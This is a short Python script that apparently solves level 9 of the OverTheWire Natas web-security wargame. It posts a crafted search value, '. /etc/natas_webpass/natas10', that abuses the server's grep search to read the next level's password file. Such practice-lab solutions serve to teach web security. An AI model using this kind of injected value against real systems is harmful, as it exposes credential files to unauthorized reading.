import requests

URL = "http://natas9.natas.labs.overthewire.org"
AUTH = ("natas9", "<password>")

def inspect():
    response = requests.post(url=URL, auth=AUTH, data={"needle": ". /etc/natas_webpass/natas10", "submit": "submit"})
    print(response.text[0:1000])

inspect()